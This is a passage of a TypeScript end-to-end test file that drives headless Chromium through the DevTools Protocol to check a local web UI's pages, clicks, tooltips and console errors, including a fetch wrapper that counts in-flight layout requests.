// Opt-in headless Chromium CDP end-to-end test suite for batolin ui (0034 UI page API).
// Skipped by default: set `BATOLIN_E2E_CHROME=/path/to/chrome` to enable. When unset, this file
// does not scan user or system directories and does not spawn `demo/ui-demo.ts`.
// `pnpm test:browser` runs it alone; CI does, with the runner's Chrome (.github/workflows/check.yml).
//
// When enabled, boots `demo/ui-demo.ts` (real UiServer + strict CSP + one-time tokens) and drives
// Chromium via Node's built-in WebSocket + DevTools Protocol:
//   - Zero console errors, zero uncaught exceptions, zero CSP violations across /, /overlay, /signal-lab
//   - Decision inbox proposal flow (`proposal.show` -> widens + passphrase confirm)
//   - Pending join claim flow (`join.claim` -> `proposal.show` verification code)
//   - Seat drawer (`seat.enter`, read-only transcript, disabled composer)
//   - Operations view (rules, accounts, doctor)
//   - Overlay (/overlay): 3 tabs (needs / active / all) and bead morph
//   - Signal Bead Lab (/signal-lab): alabaster default and zero borders
//
// Set `E2E_SCREENSHOT_DIR=/path` to dump visual QA PNG screenshots for every major state.

import assert from "node:assert/strict";
import { type ChildProcess, spawn } from "node:child_process";
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { after, before, describe, it } from "node:test";
import { joinPageOf } from "../src/cli/join-page-text.ts";
import { setupPageOf } from "../src/cli/setup-page-text.ts";
import type { Ask } from "../src/cloud/admission-wait.ts";
import { JoinAsks } from "../src/local/join-asks.ts";
import { SETUP_AGAIN_MS, SetupAsks } from "../src/local/setup-asks.ts";
import { readInvite, writeInvite } from "../src/protocol/admission.ts";
import { joinAssets } from "../src/ui/join-page/assets.ts";
import { setupAssets } from "../src/ui/setup-page/assets.ts";
import { freePort } from "./hub/ports.ts";

const CHROME_BIN = process.env["BATOLIN_E2E_CHROME"]?.trim() || null;

async function waitForHttp(url: string, timeoutMs = 10_000): Promise<void> {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    try {
      const r = await fetch(url);
      if (r.ok || r.status === 302) return;
    } catch {
      // retry
    }
    await new Promise((r) => setTimeout(r, 100));
  }
  throw new Error(`Timed out waiting for ${url}`);
}

class CdpSession {
  private ws: WebSocket;
  private nextId = 1;
  private pending = new Map<
    number,
    { resolve: (v: Record<string, unknown>) => void; reject: (e: Error) => void }
  >();
  readonly consoleErrors: string[] = [];
  readonly pageErrors: string[] = [];

  private constructor(ws: WebSocket) {
    this.ws = ws;
    ws.addEventListener("message", (ev) => {
      const msg = JSON.parse(String(ev.data)) as {
        id?: number;
        result?: Record<string, unknown>;
        error?: { message?: string };
        method?: string;
        params?: Record<string, unknown>;
      };
      if (msg.id !== undefined) {
        const p = this.pending.get(msg.id);
        if (p) {
          this.pending.delete(msg.id);
          if (msg.error) p.reject(new Error(msg.error.message ?? "CDP error"));
          else p.resolve(msg.result ?? {});
        }
        return;
      }
      if (msg.method === "Runtime.exceptionThrown") {
        const det = msg.params?.["exceptionDetails"] as
          | { text?: string; exception?: { description?: string } }
          | undefined;
        this.pageErrors.push(det?.exception?.description ?? det?.text ?? "exceptionThrown");
      } else if (msg.method === "Runtime.consoleAPICalled" && msg.params?.["type"] === "error") {
        const args = (msg.params?.["args"] as { value?: unknown; description?: string }[]) ?? [];
        this.consoleErrors.push(args.map((a) => String(a.value ?? a.description ?? "")).join(" "));
      } else if (msg.method === "Log.entryAdded") {
        const entry = msg.params?.["entry"] as
          | { level?: string; source?: string; text?: string }
          | undefined;
        if (entry?.level === "error") {
          this.consoleErrors.push(`[${entry.source ?? "log"}] ${entry.text ?? ""}`);
        }
      }
    });
  }

  static async connect(wsUrl: string): Promise<CdpSession> {
    const ws = new WebSocket(wsUrl);
    await new Promise<void>((resolve, reject) => {
      ws.addEventListener("open", () => resolve(), { once: true });
      ws.addEventListener("error", () => reject(new Error("CDP WebSocket failed")), { once: true });
    });
    const session = new CdpSession(ws);
    await session.send("Page.enable");
    await session.send("Runtime.enable");
    await session.send("Log.enable");
    const installLayoutRpcTracker = `(() => {
      if (window.__btlLayoutRpcTrackerInstalled) return;
      const origFetch = window.fetch;
      if (typeof origFetch !== "function") return;
      window.__btlLayoutRpcTrackerInstalled = true;
      window.__btlLayoutRpcInFlight = 0;
      const LAYOUT_OPS = new Set([
        "status.get",
        "rules.show",
        "log.query",
        "msg.get",
        "primary.list",
        "line.list",
        "local.status",
      ]);
      window.fetch = function (input, init) {
        let tracked = false;
        try {
          const url = typeof input === "string" ? input : input?.url ?? "";
          if ((url === "api" || url.endsWith("/api")) && typeof init?.body === "string") {
            const op = JSON.parse(init.body)?.op;
            if (LAYOUT_OPS.has(op)) {
              tracked = true;
              window.__btlLayoutRpcInFlight = (window.__btlLayoutRpcInFlight || 0) + 1;
            }
          }
        } catch {}
        if (!tracked) return origFetch.apply(this, arguments);
        let settled = false;
        const done = () => {
          if (settled) return;
          settled = true;
          window.__btlLayoutRpcInFlight = Math.max(0, (window.__btlLayoutRpcInFlight || 0) - 1);
        };
        try {
          return Promise.resolve(origFetch.apply(this, arguments)).then(
            (res) => {
              if (res && typeof res.clone === "function") {
                res
                  .clone()
                  .arrayBuffer()
                  .catch(() => {})
                  .finally(() => setTimeout(done, 0));
              } else {
                setTimeout(done, 0);
              }
              return res;
            },
            (err) => {
              done();
              throw err;
            },
          );
        } catch (err) {
          done();
          throw err;
        }
      };
    })();`;
    await session.send("Page.addScriptToEvaluateOnNewDocument", {
      source: installLayoutRpcTracker,
    });
    await session.eval(installLayoutRpcTracker).catch(() => {});
    await session.send("Emulation.setDeviceMetricsOverride", {
      width: 1360,
      height: 860,
      deviceScaleFactor: 2,
      mobile: false,
    });
    const cpuThrottle = Number(process.env["BATOLIN_E2E_CPU_THROTTLE"] ?? 0);
    if (cpuThrottle > 1) {
      await session.send("Emulation.setCPUThrottlingRate", { rate: cpuThrottle });
    }
    return session;
  }

  async send(
    method: string,
    params: Record<string, unknown> = {},
  ): Promise<Record<string, unknown>> {
    const id = this.nextId++;
    return await new Promise((resolve, reject) => {
      const timer = setTimeout(() => {
        this.pending.delete(id);
        reject(new Error(`CDP timeout: ${method}`));
      }, 15_000);
      this.pending.set(id, {
        resolve: (v) => {
          clearTimeout(timer);
          resolve(v);
        },
        reject: (e) => {
          clearTimeout(timer);
          reject(e);
        },
      });
      this.ws.send(JSON.stringify({ id, method, params }));
    });
  }

  async eval<T = unknown>(expression: string): Promise<T> {
    const res = await this.send("Runtime.evaluate", {
      expression,
      awaitPromise: true,
      returnByValue: true,
    });
    const ex = res["exceptionDetails"] as
      | { text?: string; exception?: { description?: string } }
      | undefined;
    if (ex) {
      throw new Error(ex.exception?.description ?? ex.text ?? "Eval failed");
    }
    const val = res["result"] as { value?: T } | undefined;
    return val?.value as T;
  }

  async waitFor(expression: string, timeoutMs = 8000): Promise<void> {
    const deadline = Date.now() + timeoutMs;
    while (Date.now() < deadline) {
      if (await this.eval<boolean>(`Boolean(${expression})`)) return;
      await new Promise((r) => setTimeout(r, 70));
    }
    throw new Error(
      `waitFor timed out: ${expression}\npageErrors=${JSON.stringify(this.pageErrors)}\nconsoleErrors=${JSON.stringify(this.consoleErrors)}`,
    );
  }

  /**
   * Waits until the seat drawer is open and as large as it will be: it opens scaled, and what is
   * measured in it meanwhile is narrower than it is (#1180).
   */
  drawerOpened(): Promise<void> {
    return this.waitFor(`(() => {
      const drawer = document.getElementById("seat-drawer");
      if (drawer.hidden || !drawer.classList.contains("is-open")) return false;
      if (drawer.getAnimations().some((a) => a.playState !== "finished")) return false;
      const m = new DOMMatrixReadOnly(getComputedStyle(drawer).transform);
      return m.a === 1 && m.d === 1;
    })()`);
  }

  /**
   * Loads a page, `url` or the same one again, and waits until it is there: what is looked at next
   * is never the page from before, which may well show what is waited for (#1017).
   */
  async load(url?: string): Promise<void> {
    await this.eval("window.__pageBefore = true");
    await (url === undefined ? this.send("Page.reload") : this.send("Page.navigate", { url }));
    const deadline = Date.now() + 8000;
    while (Date.now() < deadline) {
      const before = await this.eval<boolean>("window.__pageBefore === true").catch((e: Error) => {
        // Asked of a page that went away before it answered: the new one is asked next.
        if (/navigated or closed|context was destroyed/.test(e.message)) return true;
        throw e;
      });
      if (!before) return;
      await new Promise((r) => setTimeout(r, 70));
    }
    throw new Error(`the page was not loaded in time: ${url ?? "the same again"}`);
  }

  /** Chooses a line, once it is listed: before that the choice is of nothing, and lost (#843). */
  async chooseLine(line: string): Promise<void> {
    const name = JSON.stringify(line);
    await this.waitFor(
      `[...(document.getElementById("line-select")?.options ?? [])].some((o) => o.value === ${name})`,
    );
    await this.eval(`(() => {
      const sel = document.getElementById("line-select");
      sel.value = ${name};
      sel.dispatchEvent(new Event("change", { bubbles: true }));
    })()`);
  }

  async click(selector: string): Promise<void> {
    const ok = await this.eval<boolean>(`(() => {
      const n = document.querySelector(${JSON.stringify(selector)});
      if (!n) return false;
      if (typeof n.click === "function") {
        n.click();
      } else {
        n.dispatchEvent(new MouseEvent("click", { bubbles: true, cancelable: true }));
      }
      return true;
    })()`);
    assert.equal(ok, true, `click target not found: ${selector}`);
  }

  /**
   * A press and release of the mouse where `selector` is. After a line switch, initial load, or
   * sheet/drawer opening, asynchronous layout RPCs, `fitToView()` camera glides, and finite CSS
   * transitions on ancestors (such as `#seat-drawer`'s `0.21s` `scaleX(0.72 -> 1)` expansion) can
   * keep moving the target: pressing early can hit a neighbouring control (e.g. a `Remove` button
   * next to `#drawer-close`, opening `#seat-form-backdrop`, #1253). Wait until layout RPCs and
   * finite ancestor animations/transitions finish, `selector`'s box holds steady across
   * consecutive animation frames, and `elementFromPoint` hits `whole` before dispatching mouse
   * input; stop immediately if a missed click opens another overlay surface.
   */
  async clickReal(selector: string): Promise<void> {
    const q = JSON.stringify(selector);
    const OVERLAY_SURFACES = [
      "#seat-drawer",
      "#drawer-backdrop",
      "#proposal-sheet",
      "#proposal-backdrop",
      "#link-confirm-sheet",
      "#link-confirm-backdrop",
      "#seat-form-sheet",
      "#seat-form-backdrop",
      "#seat-rebind-sheet",
      "#seat-rebind-backdrop",
      "#line-describe-sheet",
      "#line-describe-backdrop",
      "#cmd-palette",
      "#palette-backdrop",
      "#bg-popover",
      "#history-popover",
      "#notify-popover",
      "#avatar-popover",
      "#ui-menu",
    ];
    const overlayListJson = JSON.stringify(OVERLAY_SURFACES);
    let firstDiag = "";
    let lastDiag = "";
    const noteDiag = (detail: string) => {
      if (firstDiag === "") firstDiag = detail;
      lastDiag = detail;
    };

    for (let attempt = 0; attempt < 5; attempt++) {
      const settleMs = attempt === 0 ? 4500 : 1800;
      const probe = await this.eval<{
        status: "ready" | "invisible" | "moving" | "covered";
        x: number;
        y: number;
        topName: string;
        movingReason: string;
        openOverlays: string[];
      }>(`(async () => {
        const describeNode = (t) => {
          if (!t) return "nothing";
          return (
            t.nodeName +
            (t.id ? "#" + t.id : "") +
            "." +
            (t.getAttribute?.("class") ?? "")
          );
        };
        const isFiniteRunningAnim = (a) => {
          if (!a || a.playState !== "running") return false;
          const iters = a.effect?.getComputedTiming?.().iterations;
          return iters !== Infinity;
        };
        const findMovingAncestor = (el) => {
          const SCALED_SURFACE_SEL =
            ".seat-drawer, .cmd-palette, .perm-inspector, .proposal-sheet, .link-confirm-sheet, .seat-form-sheet";
          for (let cur = el; cur; cur = cur.parentElement) {
            if (cur.matches?.(SCALED_SURFACE_SEL)) {
              if (!cur.classList.contains("is-open") || cur.classList.contains("is-closing")) {
                return describeNode(cur) + "[not-open]";
              }
              const m = new DOMMatrixReadOnly(getComputedStyle(cur).transform);
              if (Math.abs(m.a - 1) > 0.002 || Math.abs(m.d - 1) > 0.002) {
                return describeNode(cur) + "[scale=" + m.a.toFixed(3) + "," + m.d.toFixed(3) + "]";
              }
            }
            const anims = cur.getAnimations?.() ?? [];
            if (anims.some(isFiniteRunningAnim)) {
              return describeNode(cur) + "[animating]";
            }
          }
          return "";
        };
        const listOpenOverlays = () => {
          const open = [];
          for (const sel of ${overlayListJson}) {
            const el = document.querySelector(sel);
            if (el && !el.hidden && !el.classList.contains("is-closing")) open.push(sel);
          }
          return open;
        };
        const CANDIDATES = [
          [0.5, 0.5],
          [0.5, 0.42],
          [0.42, 0.5],
          [0.58, 0.5],
          [0.18, 0.5],
          [0.82, 0.5],
        ];
        const t0 = performance.now();
        const deadline = t0 + ${settleMs};
        const rpcDeadline = t0 + 3500;
        let prevRect = null;
        let prevWorldTransform = null;
        let stableFrames = 0;
        let lastVisible = false;
        let lastTopName = "nothing";
        let lastMovingReason = "";
        let bestX = 0;
        let bestY = 0;

        while (performance.now() < deadline) {
          const n = document.querySelector(${q});
          if (!n) {
            prevRect = null;
            prevWorldTransform = null;
            stableFrames = 0;
            await new Promise((r) => requestAnimationFrame(r));
            continue;
          }
          const whole = n.closest("[data-seat]") ?? n;
          const inBoard = whole.closest("#territory-viewport") !== null;
          const r = n.getBoundingClientRect();
          if (r.width <= 0 || r.height <= 0) {
            prevRect = null;
            prevWorldTransform = null;
            stableFrames = 0;
            await new Promise((r) => requestAnimationFrame(r));
            continue;
          }
          lastVisible = true;
          const cx = r.left + r.width / 2;
          const cy = r.top + r.height / 2;
          bestX = cx;
          bestY = cy;

          const rpcBusy =
            (window.__btlLayoutRpcInFlight || 0) > 0 && performance.now() < rpcDeadline;
          const bootFitPending = inBoard && performance.now() < 280;
          const dockAnimating =
            inBoard &&
            Boolean(
              document
                .getElementById("timeline-dock")
                ?.getAnimations?.()
                .some(isFiniteRunningAnim),
            );
          const ancestorMoving = findMovingAncestor(n);
          const curWorldTransform = inBoard
            ? (document.getElementById("territory-world")?.style.transform ?? "")
            : "";

          let hitPt = null;
          for (const [rx, ry] of CANDIDATES) {
            const px = r.left + r.width * rx;
            const py = r.top + r.height * ry;
            if (px < 0 || py < 0 || px >= window.innerWidth || py >= window.innerHeight) continue;
            const topEl = document.elementFromPoint(px, py);
            if (whole.contains(topEl)) {
              hitPt = { x: px, y: py };
              break;
            }
            if (rx === 0.5 && ry === 0.5) lastTopName = describeNode(topEl);
          }

          if (rpcBusy || bootFitPending || dockAnimating || ancestorMoving !== "") {
            lastMovingReason =
              ancestorMoving ||
              (dockAnimating ? "#timeline-dock[animating]" : rpcBusy ? "layout-rpc" : "boot-fit");
            prevRect = { left: r.left, top: r.top, width: r.width, height: r.height };
            prevWorldTransform = curWorldTransform;
            stableFrames = 0;
            await new Promise((r) => requestAnimationFrame(r));
            continue;
          }
          if (hitPt === null) {
            lastMovingReason = "";
            prevRect = { left: r.left, top: r.top, width: r.width, height: r.height };
            prevWorldTransform = curWorldTransform;
            stableFrames = 0;
            await new Promise((r) => requestAnimationFrame(r));
            continue;
          }
          lastMovingReason = "";

          bestX = hitPt.x;
          bestY = hitPt.y;
          const sameRect =
            prevRect !== null &&
            prevWorldTransform === curWorldTransform &&
            Math.abs(r.left - prevRect.left) < 0.25 &&
            Math.abs(r.top - prevRect.top) < 0.25 &&
            Math.abs(r.width - prevRect.width) < 0.25 &&
            Math.abs(r.height - prevRect.height) < 0.25;
          prevRect = { left: r.left, top: r.top, width: r.width, height: r.height };
          prevWorldTransform = curWorldTransform;
          stableFrames = sameRect ? stableFrames + 1 : 1;

          if (stableFrames >= 3) {
            window.__pressed = {
              down: false,
              up: false,
              downName: "nothing",
              upName: "nothing",
            };
            const checkHit = (e, phase) => {
              const cur = document.querySelector(${q});
              const t = e.target;
              // A box inside a seat is covered by the seat's text: the seat was pressed all the same.
              const curWhole = cur?.closest("[data-seat]") ?? cur;
              window.__pressed[phase] = curWhole?.contains(t) === true;
              window.__pressed[phase + "Name"] = describeNode(t);
            };
            addEventListener("pointerdown", (e) => checkHit(e, "down"), {
              capture: true,
              once: true,
            });
            addEventListener("pointerup", (e) => checkHit(e, "up"), {
              capture: true,
              once: true,
            });
            return {
              status: "ready",
              x: bestX,
              y: bestY,
              topName: "",
              movingReason: "",
              openOverlays: listOpenOverlays(),
            };
          }
          await new Promise((r) => requestAnimationFrame(r));
        }

        if (!lastVisible) {
          return {
            status: "invisible",
            x: 0,
            y: 0,
            topName: "nothing",
            movingReason: "",
            openOverlays: [],
          };
        }
        if (lastMovingReason !== "") {
          return {
            status: "moving",
            x: bestX,
            y: bestY,
            topName: lastTopName,
            movingReason: lastMovingReason,
            openOverlays: [],
          };
        }
        return {
          status: "covered",
          x: bestX,
          y: bestY,
          topName: lastTopName,
          movingReason: "",
          openOverlays: [],
        };
      })()`);

      assert.notEqual(probe.status, "invisible", `clickReal target not visible: ${selector}`);
      if (probe.status !== "ready") {
        noteDiag(
          probe.status === "moving"
            ? `attempt#${attempt + 1} moving=${probe.movingReason}`
            : `attempt#${attempt + 1} covered-by=${probe.topName}`,
        );
        await new Promise((r) => setTimeout(r, 200));
        continue;
      }

      const at = { x: probe.x, y: probe.y };
      await this.send("Input.dispatchMouseEvent", { type: "mouseMoved", ...at });
      const left = { ...at, button: "left", clickCount: 1 };
      await this.send("Input.dispatchMouseEvent", { type: "mousePressed", ...left });
      await this.send("Input.dispatchMouseEvent", { type: "mouseReleased", ...left });
      const afterMiss = await this.eval<{
        pressed: {
          down: boolean;
          up: boolean;
          downName: string;
          upName: string;
        } | null;
        newlyOpened: string[];
      }>(`(async () => {
        const pressed = window.__pressed ?? null;
        if (pressed?.down && pressed?.up) return { pressed, newlyOpened: [] };
        await new Promise((r) => requestAnimationFrame(r));
        const before = new Set(${JSON.stringify(probe.openOverlays)});
        const newlyOpened = [];
        for (const sel of ${overlayListJson}) {
          if (before.has(sel)) continue;
          const el = document.querySelector(sel);
          if (el && !el.hidden && !el.classList.contains("is-closing")) newlyOpened.push(sel);
        }
        return { pressed, newlyOpened };
      })()`);
      const pressed = afterMiss.pressed;
      if (pressed?.down && pressed?.up) return;
      const attemptDiag = `attempt#${attempt + 1} down=${pressed?.downName ?? "nothing"}[${Boolean(pressed?.down)}] up=${pressed?.upName ?? "nothing"}[${Boolean(pressed?.up)}]`;
      noteDiag(attemptDiag);
      if (afterMiss.newlyOpened.length > 0) {
        assert.fail(
          `clickReal missed ${selector} and opened ${afterMiss.newlyOpened.join(", ")} (${attemptDiag})`,
        );
      }
      await new Promise((r) => setTimeout(r, 200));
    }
    assert.fail(
      `clickReal missed ${selector} (first: ${firstDiag || "none"}; last: ${lastDiag || "none"})`,
    );
  }

  /**
   * Moves the pointer onto `selector`, re-measuring and re-moving if asynchronous layout shifts
   * move the control after a line switch (such as `#account-rail` or `#timeline-dock` settling
   * under `#zoom-fit-btn`), until `#ui-tooltip` shows `expectedText` with `opacity > 0.9` (#1182).
   * On timeout, includes `#ui-tooltip` state, `selector`'s rect, and `document.elementFromPoint`.
   */
  async hoverForUiTooltip(
    selector: string,
    expectedText: string,
    opts: {
      match?: "exact" | "includes";
      requireAbove?: boolean;
      sweepFromEdge?: boolean;
      timeoutMs?: number;
    } = {},
  ): Promise<{ x: number; y: number; top: number; bottom: number }> {
    const q = JSON.stringify(selector);
    const want = JSON.stringify(expectedText);
    const exact = (opts.match ?? "exact") === "exact";
    const needAbove = opts.requireAbove === true;
    const deadline = Date.now() + (opts.timeoutMs ?? 8000);
    let lastX = -1;
    let lastY = -1;
    let lastRectKey = "";
    let jitter = 0;

    while (Date.now() < deadline) {
      const probe = await this.eval<{
        ready: boolean;
        satisfied: boolean;
        tipShowingForTarget: boolean;
        rect: { left: number; top: number; width: number; height: number; bottom: number } | null;
        cx: number;
        cy: number;
        edgeX: number;
        pointerInside: boolean;
      }>(`(() => {
        const el = document.querySelector(${q});
        const tip = document.getElementById("ui-tooltip");
        if (!el) {
          return {
            ready: false,
            satisfied: false,
            tipShowingForTarget: false,
            rect: null,
            cx: -1,
            cy: -1,
            edgeX: -1,
            pointerInside: false,
          };
        }
        const r = el.getBoundingClientRect();
        const cx = r.left + r.width / 2;
        const cy = r.top + r.height / 2;
        const edgeX = r.left + Math.min(2, r.width * 0.2);
        const centerHit = r.width > 0 && r.height > 0 ? document.elementFromPoint(cx, cy) : null;
        const unobstructed = centerHit !== null && el.contains(centerHit);
        const lastHit = ${lastX} >= 0 ? document.elementFromPoint(${lastX}, ${lastY}) : null;
        const pointerInside = lastHit !== null && el.contains(lastHit);
        const tipHidden = Boolean(tip?.hidden);
        const tipText = tip?.textContent ?? "";
        const tipOpacity = tip ? parseFloat(getComputedStyle(tip).opacity || "0") : 0;
        const tipAbove = Boolean(tip?.classList.contains("is-above"));
        const tipVisibleCls = Boolean(tip?.classList.contains("is-visible"));
        const textOk = ${exact} ? tipText === ${want} : tipText.includes(${want});
        const aboveOk = !${needAbove} || tipAbove;
        return {
          ready: r.width > 0 && r.height > 0 && unobstructed,
          satisfied: !tipHidden && tipVisibleCls && textOk && aboveOk && tipOpacity > 0.9,
          tipShowingForTarget: !tipHidden && tipVisibleCls && textOk && aboveOk,
          rect: { left: r.left, top: r.top, width: r.width, height: r.height, bottom: r.bottom },
          cx,
          cy,
          edgeX,
          pointerInside,
        };
      })()`);

      if (probe.satisfied && probe.rect !== null) {
        return {
          x: probe.cx,
          y: probe.cy,
          top: probe.rect.top,
          bottom: probe.rect.bottom,
        };
      }

      if (probe.ready && probe.rect !== null) {
        const rectKey = `${Math.round(probe.rect.left)},${Math.round(probe.rect.top)},${Math.round(probe.rect.width)},${Math.round(probe.rect.height)}`;
        if (!probe.pointerInside || rectKey !== lastRectKey || !probe.tipShowingForTarget) {
          lastRectKey = rectKey;
          const dx = jitter % 2 === 0 ? 0 : 1;
          jitter++;
          if (opts.sweepFromEdge) {
            await this.send("Input.dispatchMouseEvent", {
              type: "mouseMoved",
              x: probe.edgeX,
              y: probe.cy,
            });
          }
          lastX = probe.cx + dx;
          lastY = probe.cy;
          await this.send("Input.dispatchMouseEvent", {
            type: "mouseMoved",
            x: lastX,
            y: lastY,
          });
        }
      }

      await new Promise((r) => setTimeout(r, 70));
    }

    const finalDiag = await this.eval<string>(`(() => {
      const el = document.querySelector(${q});
      const tip = document.getElementById("ui-tooltip");
      const r = el ? el.getBoundingClientRect() : null;
      const hitAt = (x, y) => {
        if (x < 0 || y < 0) return "none";
        const h = document.elementFromPoint(x, y);
        return h ? h.tagName + (h.id ? "#" + h.id : "") + "." + String(h.className ?? "") : "null";
      };
      return JSON.stringify({
        tipHidden: tip?.hidden ?? null,
        tipClasses: tip?.className ?? null,
        tipOpacity: tip ? getComputedStyle(tip).opacity : null,
        tipText: tip?.textContent ?? null,
        btnRect: r ? { left: Math.round(r.left), top: Math.round(r.top), width: Math.round(r.width), height: Math.round(r.height) } : null,
        pointerAt: { x: Math.round(${lastX}), y: Math.round(${lastY}), elementFromPoint: hitAt(${lastX}, ${lastY}) },
        btnCenterHit: r ? hitAt(r.left + r.width / 2, r.top + r.height / 2) : "no-rect",
      });
    })()`);
    throw new Error(
      `hoverForUiTooltip timed out for ${selector} (${expectedText}): ${finalDiag}\npageErrors=${JSON.stringify(this.pageErrors)}\nconsoleErrors=${JSON.stringify(this.consoleErrors)}`,
    );
  }

  /**
   * Moves the pointer onto a board SVG target (`selector`), waiting for in-flight layout RPCs and
   * re-measuring / re-moving whenever asynchronous board layout (`rules.show`, `log.query`,
   * `#timeline-dock`, or `fitToView` camera animation) shifts or rebuilds `#territory-graph`,
   * until `#canvas-tooltip` remains visible on a stationary target (and matches optional
   * `expectedText`, #1253).
   */
  async hoverForCanvasTooltip(
    selector: string,
    opts: {
      expectedText?: string;
      timeoutMs?: number;
    } = {},
  ): Promise<{ x: number; y: number; text: string }> {
    const q = JSON.stringify(selector);
    const want = JSON.stringify(opts.expectedText ?? "");
    const startedAt = Date.now();
    const rpcGraceUntil = startedAt + 2000;
    const deadline = startedAt + (opts.timeoutMs ?? 8000);
    let lastX = -1;
    let lastY = -1;
    let lastRectKey = "";
    let jitter = 0;

    while (Date.now() < deadline) {
      const allowRpcWait = Date.now() < rpcGraceUntil;
      const probe = await this.eval<{
        layoutBusy: boolean;
        ready: boolean;
        satisfied: boolean;
        tipShowingForTarget: boolean;
        tipText: string;
        rectKey: string;
        hx: number;
        hy: number;
        pointerInside: boolean;
      }>(`(async () => {
        const CANDIDATES = [
          [0.45, 0.5],
          [0.3, 0.5],
          [0.65, 0.5],
          [0.45, 0.32],
          [0.45, 0.68],
          [0.72, 0.32],
          [0.72, 0.68],
        ];
        const subBadgeSel = ".t-port, .t-dream-cloud, .t-rescue-flame, .t-seat-rule-btn";
        const el = document.querySelector(${q});
        const tip = document.getElementById("canvas-tooltip");
        if (!el) {
          return {
            layoutBusy: false,
            ready: false,
            satisfied: false,
            tipShowingForTarget: false,
            tipText: "",
            rectKey: "",
            hx: -1,
            hy: -1,
            pointerInside: false,
          };
        }
        const isFiniteRunningAnim = (a) => {
          if (!a || a.playState !== "running") return false;
          const iters = a.effect?.getComputedTiming?.().iterations;
          return iters !== Infinity;
        };
        let ancestorAnimating = false;
        for (let cur = el; cur; cur = cur.parentElement) {
          if ((cur.getAnimations?.() ?? []).some(isFiniteRunningAnim)) {
            ancestorAnimating = true;
            break;
          }
        }
        const inBoard = el.closest("#territory-viewport") !== null;
        const rpcBusy = (window.__btlLayoutRpcInFlight || 0) > 0;
        const bootFitPending = inBoard && performance.now() < 280;
        const dockAnimating =
          inBoard &&
          Boolean(
            document
              .getElementById("timeline-dock")
              ?.getAnimations?.()
              .some(isFiniteRunningAnim),
          );
        const layoutBusy =
          ancestorAnimating || (${allowRpcWait} && (rpcBusy || bootFitPending || dockAnimating));

        const box = el.querySelector(":scope > .t-node-box") ?? el;
        const r = box.getBoundingClientRect();
        const ownSubBadge = el.closest(subBadgeSel);
        const isCleanHit = (node) =>
          node !== null && el.contains(node) && node.closest(subBadgeSel) === ownSubBadge;

        let hx = r.left + r.width * 0.45;
        let hy = r.top + r.height * 0.5;
        let unobstructed = false;
        if (r.width > 0 && r.height > 0) {
          for (const [rx, ry] of CANDIDATES) {
            const px = r.left + r.width * rx;
            const py = r.top + r.height * ry;
            if (px < 0 || py < 0 || px >= window.innerWidth || py >= window.innerHeight) continue;
            if (isCleanHit(document.elementFromPoint(px, py))) {
              hx = px;
              hy = py;
              unobstructed = true;
              break;
            }
          }
        }

        const rectKeyOf = (b) =>
          Math.round(b.left) + "," + Math.round(b.top) + "," + Math.round(b.width) + "," + Math.round(b.height);
        const rectKey = r.width > 0 && r.height > 0 ? rectKeyOf(r) : "";
        const lastHit = ${lastX} >= 0 ? document.elementFromPoint(${lastX}, ${lastY}) : null;
        const pointerInside = isCleanHit(lastHit);
        const wantText = ${want};
        const tipVisibleNow = () => {
          const curTip = document.getElementById("canvas-tooltip");
          if (!curTip || curTip.hidden) return false;
          const txt = curTip.textContent ?? "";
          return wantText === "" || txt.includes(wantText);
        };

        const initialOk = !layoutBusy && unobstructed && pointerInside && tipVisibleNow();
        if (!initialOk) {
          return {
            layoutBusy,
            ready: !layoutBusy && r.width > 0 && r.height > 0 && unobstructed,
            satisfied: false,
            tipShowingForTarget: tipVisibleNow(),
            tipText: tip?.textContent ?? "",
            rectKey,
            hx,
            hy,
            pointerInside,
          };
        }

        // Confirm across one animation frame that fitToView / SVG rebuild did not move the node
        // or hide #canvas-tooltip immediately after mouseMoved.
        await new Promise((resolve) => requestAnimationFrame(resolve));
        const el2 = document.querySelector(${q});
        const box2 = el2?.querySelector(":scope > .t-node-box") ?? el2;
        const r2 = box2 ? box2.getBoundingClientRect() : null;
        const settledRectKey = r2 && r2.width > 0 && r2.height > 0 ? rectKeyOf(r2) : "";
        const stillHit =
          el2 === el &&
          settledRectKey === rectKey &&
          isCleanHit(document.elementFromPoint(${lastX}, ${lastY})) &&
          tipVisibleNow();
        return {
          layoutBusy: false,
          ready: r2 !== null && r2.width > 0 && r2.height > 0 && unobstructed,
          satisfied: stillHit,
          tipShowingForTarget: tipVisibleNow(),
          tipText: document.getElementById("canvas-tooltip")?.textContent ?? "",
          rectKey: settledRectKey || rectKey,
          hx,
          hy,
          pointerInside: stillHit,
        };
      })()`);

      if (probe.satisfied) {
        return {
          x: lastX >= 0 ? lastX : probe.hx,
          y: lastY >= 0 ? lastY : probe.hy,
          text: probe.tipText,
        };
      }

      if (probe.ready) {
        if (!probe.pointerInside || probe.rectKey !== lastRectKey || !probe.tipShowingForTarget) {
          lastRectKey = probe.rectKey;
          const dx = jitter % 2 === 0 ? 0 : 1;
          jitter++;
          lastX = Math.round(probe.hx) + dx;
          lastY = Math.round(probe.hy);
          await this.send("Input.dispatchMouseEvent", {
            type: "mouseMoved",
            x: lastX,
            y: lastY,
          });
        }
      }

      await new Promise((r) => setTimeout(r, 70));
    }

    const finalDiag = await this.eval<string>(`(() => {
      const el = document.querySelector(${q});
      const box = el?.querySelector(":scope > .t-node-box") ?? el;
      const tip = document.getElementById("canvas-tooltip");
      const r = box ? box.getBoundingClientRect() : null;
      const hitAt = (x, y) => {
        if (x < 0 || y < 0) return "none";
        const h = document.elementFromPoint(x, y);
        if (!h) return "null";
        const cls = typeof h.className === "string" ? h.className : (h.getAttribute("class") ?? "");
        return h.tagName + (h.id ? "#" + h.id : "") + "." + cls;
      };
      return JSON.stringify({
        tipHidden: tip?.hidden ?? null,
        tipTransform: tip?.style.transform ?? null,
        tipText: tip?.textContent ?? null,
        layoutRpcInFlight: window.__btlLayoutRpcInFlight || 0,
        targetRect: r
          ? {
              left: Math.round(r.left),
              top: Math.round(r.top),
              width: Math.round(r.width),
              height: Math.round(r.height),
            }
          : null,
        pointerAt: {
          x: Math.round(${lastX}),
          y: Math.round(${lastY}),
          elementFromPoint: hitAt(${lastX}, ${lastY}),
        },
        targetCenterHit: r ? hitAt(r.left + r.width * 0.45, r.top + r.height * 0.5) : "no-rect",
      });
    })()`);
    const label = opts.expectedText ? ` (${opts.expectedText})` : "";
    throw new Error(
